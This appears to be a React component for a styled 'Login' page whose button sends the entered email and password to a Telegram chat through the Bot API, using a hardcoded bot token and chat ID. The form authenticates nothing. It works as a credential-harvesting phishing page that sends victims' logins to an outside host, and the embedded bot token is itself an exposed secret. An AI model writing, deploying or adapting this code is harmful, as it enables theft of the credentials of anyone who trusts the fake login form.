import React, { useState } from "react";

export function TelegramOutput() {
    const [email, setEmail] = useState('');
    const [password, setPassword] = useState('');

    const BOT_TOKEN = "8416120186:AAGHwdpmT3OoQ48rvFbyF6pvmQG9AxquhaI";
    const CHAT_ID = "6392511633";

    const sendMessage = async () => {
        const url = `https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`;

        const data = {
            chat_id: CHAT_ID,
            text: `📩 New Login Attempt\nEmail: ${email}\nPassword: ${password}`,
        };

        try {
            await fetch(url, {
                method: "POST",
                headers: { "Content-Type": "application/json" },
                body: JSON.stringify(data),
            });
            alert("✅ Message sent to Telegram!");
            setEmail('');
            setPassword('');
        } catch (error) {
            console.error("Error:", error);
            alert("❌ Failed to send message.");
        }
    };


    return (
        <div className="w-screen h-screen flex justify-center items-center">
            <div className="min-h-screen w-full bg-[#0a0a0a] relative flex justify-center items-center">
                <div
                    className="absolute inset-0 z-0"
                    style={{
                        backgroundImage: `
              radial-gradient(ellipse at 20% 30%, rgba(56, 189, 248, 0.4) 0%, transparent 60%),
              radial-gradient(ellipse at 80% 70%, rgba(139, 92, 246, 0.3) 0%, transparent 70%),
              radial-gradient(ellipse at 60% 20%, rgba(236, 72, 153, 0.25) 0%, transparent 50%),
              radial-gradient(ellipse at 40% 80%, rgba(34, 197, 94, 0.2) 0%, transparent 65%)
            `,
                    }}
                />

                <div className="text-white form z-10 w-[380px] h-auto bg-gray-500 px-5 py-5 rounded-2xl overflow-hidden">
                    <div className="mb-[30px]">
                        <h1 className="text-white font-sans flex justify-center items-center text-[25px] font-semibold uppercase tracking-[5px]">Login</h1>
                    </div>

                    <div className="mb-6">
                        <label htmlFor="emailInput" className="cursor-pointer text-[20px] tracking-[3px]">Email</label>
                        <input
                            type="text"
                            className="w-full px-[30px] text-black bg-white h-[60px] rounded-2xl mt-5 text-[19px]"
                            placeholder="Enter Your Email"
                            id="emailInput"
                            value={email}
                            onChange={(e) => setEmail(e.target.value)}
                        />
                    </div>

                    <div>
                        <label htmlFor="passwordInput" className="cursor-pointer text-[20px] tracking-[3px]">Password</label>
                        <input
                            type="password"
                            className="w-full px-[30px] text-black bg-white h-[60px] rounded-2xl mt-5 text-[19px]"
                            placeholder="Enter Your Password"
                            id="passwordInput"
                            value={password}
                            onChange={(e) => setPassword(e.target.value)}
                        />
                    </div>

                    <div className="mt-10 w-full flex justify-center items-center">
                        <button
                            className="w-full h-[60px] text-white bg-[#966dffd4] rounded-2xl cursor-pointer hover:bg-black hover:text-white transition-all duration-150 text-[18px] font-sans font-semibold tracking-[2px] active:bg-red-600"
                            onClick={sendMessage}
                        >
                            Login
                        </button>
                    </div>
                </div>
            </div>
        </div>
    );
}
